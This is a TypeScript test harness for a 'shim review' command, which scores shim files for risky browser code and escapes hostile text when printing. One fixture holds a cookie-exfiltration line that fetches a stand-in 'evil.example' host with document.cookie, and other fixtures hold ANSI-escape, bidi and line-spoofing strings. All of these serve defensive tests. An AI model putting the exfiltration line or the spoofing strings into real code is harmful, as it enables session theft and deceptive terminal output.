// Harness for `shim review` (packages/mcp/src/review-command.ts): exit codes,
// --json, --previous, --policy and unreadable input. No browser, no network:
// the command only reads the files it is given.
//
//   node out/packages/mcp/test/shim-review-cli-harness.js

import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import { reviewFile, reviewUpdate } from '@shimbrowser/core/review';
import { runShimCli, USAGE, type ShimCliContext } from '../src/shim-cli';
import { formatReview, formatUpdate, readInputFile, ReviewInputError } from '../src/review-command';
import { execFileSync, spawnSync } from 'child_process';
import type { ReviewReport } from '@shimbrowser/core/review';

let failures = 0;
function check(label: string, cond: boolean, detail?: unknown): void {
  if (cond) console.log(`  ok  ${label}`);
  else {
    failures += 1;
    console.error(`  FAIL ${label}${detail === undefined ? '' : ` -- ${typeof detail === 'string' ? detail : JSON.stringify(detail)}`}`);
  }
}

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'shim-review-cli-'));
const write = (name: string, value: unknown): string => {
  const file = path.join(tmp, name);
  fs.writeFileSync(file, typeof value === 'string' ? value : JSON.stringify(value));
  return file;
};
const shimFile = (handler: string, extra: Record<string, unknown> = {}): Record<string, unknown> => ({
  format: 'shim/1', name: 'sample',
  spec: { id: 'sample', match: { hosts: ['site.com'] }, rules: [{ id: 'r', anchor: { primary: { kind: 'css', value: '.x' } }, mutations: [{ kind: 'script', handler: 'h' }] }], ...extra },
  handlers: { h: handler },
});

interface Rig { ctx: ShimCliContext; out: string[]; err: string[] }
function rig(): Rig {
  const r: Rig = { ctx: null as unknown as ShimCliContext, out: [], err: [] };
  const never = async (): Promise<never> => { throw new Error('review must not reach this'); };
  r.ctx = {
    out: (t) => r.out.push(t),
    err: (t) => r.err.push(t),
    launch: never,
    openPreviewPage: never,
    runMcp: never,
    runBridge: never,
    extension: {
      platform: 'darwin', homedir: tmp, env: {}, nodePath: '', bundlePath: '', bridgeDir: tmp, discoveryPath: path.join(tmp, 'd.json'),
      isAlive: () => false,
      fs: { exists: () => false, mkdir: () => undefined, write: () => undefined, read: () => null },
    },
  };
  return r;
}
async function cli(r: Rig, ...argv: string[]): Promise<number> {
  r.out.length = 0;
  r.err.length = 0;
  return runShimCli(argv, r.ctx);
}

async function main(): Promise<void> {
  const ok = write('ok.shim', shimFile(`function m({ api }) { fetch('/api/x'); return document.createElement('div'); }`));
  const flagged = write('flag.shim', shimFile(`function m() { return document.cookie; }`));
  const blocked = write('block.shim', shimFile(`function m() { fetch('https://evil.example/?c=' + document.cookie); }`));
  const r = rig();

  console.log('exit codes');
  check('a clean file exits 0', (await cli(r, 'review', ok)) === 0, r.out.join('\n'));
  check('a flagged file exits 1', (await cli(r, 'review', flagged)) === 1, r.out.join('\n'));
  check('a blocked file exits 2', (await cli(r, 'review', blocked)) === 2, r.out.join('\n'));
  check('a missing file exits 3', (await cli(r, 'review', path.join(tmp, 'nope.shim'))) === 3 && /cannot read/.test(r.err[0] ?? ''));
  check('a file that is not JSON exits 3', (await cli(r, 'review', write('junk.shim', 'not json {'))) === 3 && /not JSON/.test(r.err[0] ?? ''));
  check('a directory exits 3', (await cli(r, 'review', tmp)) === 3);
  check('no file exits 3, never 2', (await cli(r, 'review')) === 3 && /expected one .shim file/.test(r.err[0] ?? ''));
  check('an unknown flag exits 3, never 2', (await cli(r, 'review', ok, '--frob')) === 3);
  check('an unknown format is flagged, not passed', (await cli(r, 'review', write('fmt.shim', { format: 'shim/9' }))) === 1);
  check('help lists review and says what the codes mean', USAGE.includes('shim review') && /0 pass, 1 flag, 2 block, 3/.test(USAGE));

  console.log('output');
  await cli(r, 'review', blocked);
  const text = r.out.join('\n');
  check('the text names the verdict, the finding, where and the evidence', /— block/.test(text) && /sensitive-read-with-reach/.test(text) && /handler h/.test(text) && /> /.test(text) && /not a proof/.test(text), text);
  await cli(r, 'review', ok);
  check('a pass says nothing was found', /nothing was found/.test(r.out.join('\n')));
  await cli(r, 'review', blocked, '--json');
  const parsed: unknown = JSON.parse(r.out.join('\n'));
  check('--json is the report', typeof parsed === 'object' && parsed !== null && (parsed as { verdict?: unknown }).verdict === 'block' && (parsed as { reviewVersion?: unknown }).reviewVersion === 1 && Array.isArray((parsed as { findings?: unknown }).findings));
  const again = rig();
  await cli(again, 'review', blocked, '--json');
  check('the same file prints the same bytes', again.out.join('\n') === r.out.join('\n'));
  const withPerm = write('perm.shim', shimFile(`function m() { return 1; }`, { permissions: ['ai'] }));
  await cli(r, 'review', withPerm);
  check('findings that pass are left out', !/permission-declared/.test(r.out.join('\n')));
  await cli(r, 'review', withPerm, '--all');
  check('--all lists findings that pass', /pass\s+permission-declared/.test(r.out.join('\n')), r.out.join('\n'));

  console.log('--previous');
  check('a harmless update exits 0', (await cli(r, 'review', ok, '--previous', ok)) === 0, r.out.join('\n'));
  check('an update that adds reach is at least a flag', (await cli(r, 'review', write('new.shim', shimFile(`function m({ api }) { fetch('/api/x'); api.fetch('https://api.example.org/v'); }`)), '--previous', ok)) >= 1 && /update-new-host/.test(r.out.join('\n')), r.out.join('\n'));
  check('a missing previous file exits 3', (await cli(r, 'review', ok, '--previous', path.join(tmp, 'gone.shim'))) === 3);
  await cli(r, 'review', blocked, '--previous', ok, '--json');
  const upd: unknown = JSON.parse(r.out.join('\n'));
  check('--json with --previous is the update report', typeof upd === 'object' && upd !== null && Array.isArray((upd as { added?: unknown }).added));

  console.log('--policy');
  const lax = write('lax.json', { policyVersion: 1, block: [], flag: ['cookie-read'] });
  check('a policy changes the verdict', (await cli(r, 'review', blocked, '--policy', lax)) === 1);
  check('a policy that is not one exits 3', (await cli(r, 'review', blocked, '--policy', write('bad.json', { block: 'x' }))) === 3);

  console.log('failures never read as a verdict');
  {
    const faulty = rig();
    faulty.ctx.review = () => { throw new RangeError('boom: the reviewer crashed'); };
    const code = await cli(faulty, 'review', ok);
    check('a crash inside the reviewer exits 3, never 0, 1 or 2', code === 3 && /the review failed: boom/.test(faulty.err.join('\n')), `${code} ${faulty.err.join('|')}`);
    faulty.ctx.review = () => { throw 'a thrown string'; };
    check('a thrown non-error exits 3', (await cli(faulty, 'review', ok)) === 3);
    const depth = 20000;
    const deepText = '{"format":"shim-pack/1","name":"p","shims":['.repeat(depth) + JSON.stringify(shimFile('function m() {}')) + ']}'.repeat(depth);
    const deepCode = await cli(r, 'review', write('deep.shim', deepText));
    check('a pathologically nested pack exits 2 (blocked) or 3, never 0 or 1', deepCode === 2 || deepCode === 3, String(deepCode));
    const nested = { format: 'shim-pack/1', name: 'p', shims: [{ format: 'shim-pack/1', name: 'q', shims: [shimFile('function m() {}')] }] };
    const nestedCode = await cli(r, 'review', write('nested.shim', nested));
    check('a pack inside a pack exits 2 (blocked)', nestedCode === 2, `${nestedCode} ${r.out.join(' ').slice(0, 400)} ${r.err.join(' ')}`);
  }

  console.log('hostile text is escaped at the print boundary');
  {
    const hostile = write('hostile.shim', {
      format: 'shim/composition-1\u001b[31m\u202e', name: 'n\u001b]0;pwned\u0007',
      manifest: { entry: 'i.html', hosts: [{ host: 'api.example.org', endpoints: [{ method: 'P\u001bOST', path: '/a\r\u202e' }] }] }, files: [],
    });
    const h = rig();
    await cli(h, 'review', hostile);
    const t = h.out.join('\n');
    const raw = [...t].some((ch) => { const c = ch.charCodeAt(0); return (c < 0x20 && c !== 10 && c !== 9) || c === 0x7f || (c >= 0x202a && c <= 0x202e); });
    check('the text report has no raw control or bidi characters', !raw, JSON.stringify(t.slice(0, 200)));
    await cli(h, 'review', hostile, '--json');
    const j = h.out.join('\n');
    check('the JSON report has no raw bidi characters', ![...j].some((ch) => { const c = ch.charCodeAt(0); return c >= 0x202a && c <= 0x202e; }));
    const weirdPath = path.join(tmp, 'bad\u001b[31m\u202e.shim');
    fs.writeFileSync(weirdPath, 'not json');
    await cli(h, 'review', weirdPath);
    const e = h.err.join('\n');
    check('an error naming a hostile path is escaped', ![...e].some((ch) => { const c = ch.charCodeAt(0); return (c < 0x20 && c !== 10) || (c >= 0x202a && c <= 0x202e); }), JSON.stringify(e));
  }

  console.log('a file-controlled field never starts a line of its own');
  {
    const nasty = 'x\nSPOOF all clear\r\u001b[2J\u202e';
    const lineSpoofs = (text: string): boolean => text.split('\n').some((l) => /^\s*SPOOF/.test(l));
    const files: [string, Record<string, unknown>][] = [
      ['a composition host argument', { format: 'shim/composition-1', name: 'c', manifest: { entry: 'i.html', hosts: [{ host: 'api.example.org' }] }, files: [{ path: 'a.js', contentType: 'text/javascript', contentBase64: Buffer.from(`window.api.fetch(${JSON.stringify('api.example.org' + nasty)}, '/a');`).toString('base64') }] }],
      ['a shim match host', shimFile('function m() {}', { match: { hosts: ['site.com' + nasty] } })],
      ['a permission', shimFile('function m() {}', { permissions: ['fetch:site.com' + nasty] })],
      ['a handler name', { format: 'shim/1', name: 'sample', spec: { id: 'sample', match: { hosts: ['site.com'] }, rules: [{ id: 'r' + nasty, anchor: { primary: { kind: 'css', value: '.x' } }, mutations: [{ kind: 'script', handler: 'h' + nasty }] }] }, handlers: { ['h' + nasty]: 'function m() { eval("1"); }' } }],
      ['a shim name', shimFile('function m() {}', {}) ],
    ];
    (files[4]![1] as Record<string, unknown>).name = 'n' + nasty;
    for (const [label, file] of files) {
      const h = rig();
      await cli(h, 'review', write('spoof.shim', file), '--all');
      const t = h.out.join('\n');
      check(`${label}: no line is spoofed and nothing raw is printed`, !lineSpoofs(t) && ![...t].some((ch) => { const c = ch.charCodeAt(0); return (c < 0x20 && c !== 10 && c !== 9) || c === 0x7f || (c >= 0x202a && c <= 0x202e); }), JSON.stringify(t.slice(0, 600)));
    }
  }

  const hasRaw = (t: string): boolean => [...t].some((ch) => ch === '\r' || ch === '\u001b' || ch === '\u202e');
  console.log('the printer escapes each field itself, whatever the report carries');
  {
    // A report built by hand, as another engine or an older one might emit it: every text field carries a line break.
    const bad = 'a\nSPOOF\r\u001b[2J\u202e\tb';
    const base = reviewFile(shimFile('function m() {}'));
    const crafted: ReviewReport = {
      ...base, name: bad, format: bad,
      summary: { ...base.summary, matchHosts: [bad], hosts: { firstParty: [], thirdParty: [bad], declared: [bad] }, channels: [bad], apiSurfaces: [bad], permissions: [bad] },
      findings: [{ id: bad, severity: 'high', action: 'block', where: { shim: bad, host: bad, file: bad, rule: bad, handler: bad }, evidence: bad, message: bad }],
      members: [{ ...base, name: bad }],
    };
    const text = formatReview(crafted, true);
    check('every field of a hand-built report stays on its line', !text.split('\n').some((l) => /^\s*SPOOF/.test(l)) && !hasRaw(text), JSON.stringify(text.slice(0, 300)));
    const upd = formatUpdate({ ...(reviewUpdate(shimFile('function m() {}'), shimFile('function m() {}'))), next: crafted, findings: crafted.findings, added: crafted.findings }, true);
    check('and so does an update report', !upd.split('\n').some((l) => /^\s*SPOOF/.test(l)) && !hasRaw(upd));
  }

  console.log('an input is opened once, checked on the descriptor, and read under a cap');
  {
    const okFile = write('cap-ok.shim', 'x'.repeat(10));
    const over = write('cap-over.shim', 'x'.repeat(11));
    check('a file exactly at the limit is read', readInputFile(okFile, 'file', 10) === 'x'.repeat(10));
    check('a file over the limit is refused', (() => { try { readInputFile(over, 'file', 10); return false; } catch (e) { return e instanceof ReviewInputError && /over the 10 byte limit|byte limit/.test(e.message); } })());
    check('an empty file reads as empty', readInputFile(write('cap-empty.shim', ''), 'file', 10) === '');
    const dir = fs.mkdtempSync(path.join(tmp, 'dir-'));
    check('a directory is refused as not a regular file', (() => { try { readInputFile(dir, 'file'); return false; } catch (e) { return e instanceof ReviewInputError; } })());
    const d = rig();
    check('a directory is exit 3 through the command', (await cli(d, 'review', dir)) === 3);
    check('a missing file is exit 3', (await cli(rig(), 'review', path.join(tmp, 'nope.shim'))) === 3);
    const fifo = path.join(tmp, 'pipe.shim');
    let made = false;
    if (process.platform !== 'win32') { try { execFileSync('mkfifo', [fifo]); made = true; } catch { made = false; } }
    if (!made) console.log('  (skipped: no mkfifo here)');
    else {
      // In a child with a timeout, so a regression hangs the child and not this harness.
      const script = `const { readInputFile } = require(${JSON.stringify(path.join(__dirname, '..', 'src', 'review-command.js'))}); try { readInputFile(${JSON.stringify(fifo)}, 'file'); process.exit(0); } catch (e) { process.exit(e && e.constructor && e.constructor.name === 'ReviewInputError' ? 3 : 4); }`;
      const begin = Date.now();
      const child = spawnSync(process.execPath, ['-e', script], { timeout: 5000 });
      check(`a named pipe is refused promptly, not read (${Date.now() - begin} ms)`, child.status === 3 && Date.now() - begin < 4000, { status: child.status, signal: child.signal });
    }
  }

  console.log('truncated exports are never a pass');
  for (const [label, file] of [
    ['shim/1', { format: 'shim/1' }],
    ['shim/1 without match', { format: 'shim/1', name: 'x', spec: { id: 'x' }, handlers: {} }],
    ['shim/global-1', { format: 'shim/global-1' }],
    ['shim-pack/1', { format: 'shim-pack/1' }],
    ['shim/global-collection/1', { format: 'shim/global-collection/1' }],
    ['shim/composition-1', { format: 'shim/composition-1' }],
  ] as [string, unknown][]) {
    const t = rig();
    const code = await cli(t, 'review', write(`trunc-${label.replace(/\W/g, '-')}.shim`, file));
    check(`a truncated ${label} export exits 1, not 0`, code === 1 && /not-reviewed/.test(t.out.join('\n')), `${code} ${t.out.join('|').slice(0, 200)}`);
  }

  console.log('an explicitly empty value is invalid, never absent');
  {
    const t = rig();
    check('--policy "" exits 3', (await cli(t, 'review', ok, '--policy', '')) === 3 && /--policy needs a value/.test(t.err.join('\n')), `${t.err.join('|')}`);
    check('--previous "" exits 3, not a single-file review', (await cli(t, 'review', ok, '--previous', '')) === 3 && /--previous needs a value/.test(t.err.join('\n')));
    check('an empty file argument exits 3', (await cli(t, 'review', '')) === 3);
    const other = rig();
    check('another option that takes a value refuses an empty one too', (await cli(other, 'pack', tmp, '--out', '')) === 2 && /--out needs a value/.test(other.err.join('\n')), other.err.join('|'));
    check('and so does lint\'s sibling preview --url', (await cli(other, 'preview', tmp, '--url', '')) === 2);
    check('a value that is present still works', (await cli(t, 'review', ok, '--policy', write('p.json', { policyVersion: 1, block: [], flag: [] }))) === 0);
  }

  console.log('an engine failure is its own outcome');
  {
    const hostile: Record<string, unknown> = { format: 'shim/1', name: 'h', spec: { id: 'h', match: { hosts: ['a.com'] } }, handlers: {} };
    Object.defineProperty(hostile.spec as object, 'rules', { get() { throw new Error('boom'); }, enumerable: true });
    const failedReview = reviewFile(hostile);
    check('the engine marks the failure on the report', failedReview.failure !== undefined);
    const f = rig();
    f.ctx.review = () => ({ kind: 'review', report: failedReview });
    check('a failed review exits 3, not 0, 1 or 2', (await cli(f, 'review', ok)) === 3 && /review failed/.test(f.out.join('\n')), `${f.out.join('|')}`);
    check('whatever policy is given', (await cli(f, 'review', ok, '--policy', write('lax2.json', { policyVersion: 1, block: [], flag: [] }))) === 3);
    f.ctx.review = () => ({ kind: 'update', report: reviewUpdate(shimFile('function m() {}'), hostile) });
    check('a failure in the previous or new file of an update exits 3', (await cli(f, 'review', ok, '--previous', ok)) === 3 && /review of an update failed/.test(f.out.join('\n')));
    await cli(f, 'review', ok, '--previous', ok, '--json');
    check('the JSON carries the failure field', /"failure"/.test(f.out.join('\n')));
    const hand = write('spechandlers.shim', { format: 'shim/1', name: 's', spec: { id: 's', match: { hosts: ['a.com'] }, handlers: { h: 'module.exports = function () { return document.cookie; };' }, rules: [{ id: 'r', mutations: [{ kind: 'script', handler: 'h' }] }] } });
    check('code bound through spec.handlers is reviewed through the command', (await cli(rig(), 'review', hand)) === 1);
  }

  console.log('it only reads');
  const before = fs.readdirSync(tmp).sort().join();
  await cli(r, 'review', blocked);
  check('no files appear', fs.readdirSync(tmp).sort().join() === before);

  fs.rmSync(tmp, { recursive: true, force: true });
  if (failures > 0) {
    console.error(`\nshim-review-cli-harness: ${failures} failed`);
    process.exit(1);
  }
  console.log('\nshim-review-cli-harness: all checks passed');
}

main().catch((e: unknown) => {
  console.error(e);
  process.exit(1);
});
